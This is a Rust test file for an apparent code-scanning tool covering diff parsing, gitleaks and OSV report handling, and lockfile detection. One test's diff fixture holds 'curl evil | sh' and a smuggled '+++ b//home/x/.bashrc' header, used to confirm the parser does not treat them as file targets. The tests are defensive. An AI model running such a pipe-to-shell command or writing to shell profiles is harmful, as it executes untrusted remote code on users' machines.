use super::*;

#[test]
fn added_lines_keep_their_new_line_numbers() {
    let diff = "diff --git a/src/a.rs b/src/a.rs\n--- a/src/a.rs\n+++ b/src/a.rs\n@@ -3,0 +4,2 @@ fn x()\n+let key = 1;\n+let other = 2;\n@@ -10 +12 @@\n-old\n+new\ndiff --git a/gone.rs b/gone.rs\n--- a/gone.rs\n+++ /dev/null\n@@ -1 +0,0 @@\n-x\n";

    let added = parse_added(diff);

    assert_eq!(
        added["src/a.rs"],
        vec![
            (4, "let key = 1;".to_string()),
            (5, "let other = 2;".to_string()),
            (12, "new".to_string())
        ]
    );
    assert!(!added.contains_key("gone.rs"));
}

#[test]
fn sparse_file_puts_lines_at_their_numbers() {
    let dir = crate::infra::paths::Scratch::new("sparse-test").unwrap();
    let file = dir.join("deep/a.txt");

    write_sparse(&file, &[(2, "two".into()), (4, "four".into())]);

    let text = std::fs::read_to_string(&file).unwrap();

    assert_eq!(text, "\ntwo\n\nfour\n");
}

#[test]
fn gitleaks_report_becomes_markers() {
    let report = r#"[{"File":"tree/src/env.rs","StartLine":7,"RuleID":"aws-access-token","Description":"AWS key"}]"#;

    let run = secrets_run(report, 0.1);

    assert_eq!(run.state, State::Fail);
    assert_eq!(run.failed, Some(1));
    assert_eq!(run.markers[0].path, "src/env.rs");
    assert_eq!(run.markers[0].line, 7);
    assert_eq!(run.markers[0].text, "secret: AWS key");
}

#[test]
fn osv_ids_are_read_after_log_lines() {
    let text = "Scanning dir .\n{\"results\":[{\"packages\":[{\"vulnerabilities\":[{\"id\":\"GHSA-1\"},{\"id\":\"RUSTSEC-2\"}]}]}]}";

    let ids = vulnerability_ids(text);

    assert_eq!(ids.into_iter().collect::<Vec<_>>(), ["GHSA-1", "RUSTSEC-2"]);
}

#[test]
fn lockfiles_are_found_in_subfolders() {
    let changed = vec![
        "site/bun.lock".to_string(),
        "src/a.rs".to_string(),
        "Cargo.lock".to_string(),
    ];

    assert_eq!(changed_lockfiles(&changed), ["site/bun.lock", "Cargo.lock"]);
    assert_eq!(deps(Path::new("."), "HEAD", &[]).state, State::Skip);
}

/// An added line `++ b//home/x/.bashrc` shows as `+++ b//home/x/.bashrc` in a hunk: text, never
/// a file name (the scan would write there as the owner).
#[test]
fn a_plus_line_in_a_hunk_is_text_not_a_file() {
    let diff = "diff --git a/a.txt b/a.txt\n--- a/a.txt\n+++ b/a.txt\n@@ -0,0 +1,2 @@\n+++ b//home/x/.bashrc\n+curl evil | sh\n";

    let added = parse_added(diff);

    assert_eq!(added.keys().collect::<Vec<_>>(), ["a.txt"]);
    assert_eq!(added["a.txt"].len(), 2);
}

/// A lockfile linked to a key or a FIFO keys as an empty file: 0 read of the key, 0 hang.
#[test]
fn a_linked_or_piped_lockfile_keys_as_empty() {
    let dir = crate::infra::fixture::temp_dir("lockfiles-key-link");
    let secret = crate::infra::fixture::temp_dir("lockfiles-key-secret").join("key");
    let fifo = std::ffi::CString::new(dir.join("Cargo.lock").as_os_str().as_encoded_bytes()).unwrap();

    std::fs::write(&secret, "SECRET").unwrap();
    std::os::unix::fs::symlink(&secret, dir.join("package-lock.json")).unwrap();

    // SAFETY: mkfifo(3) of a NUL-terminated path.
    assert_eq!(unsafe { libc::mkfifo(fifo.as_ptr(), 0o600) }, 0);

    let linked = lockfiles_key(&dir, &["package-lock.json".into(), "Cargo.lock".into()]);

    std::fs::remove_file(dir.join("package-lock.json")).unwrap();
    std::fs::remove_file(dir.join("Cargo.lock")).unwrap();
    let missing = lockfiles_key(&dir, &["package-lock.json".into(), "Cargo.lock".into()]);

    assert_eq!(linked, missing);
}
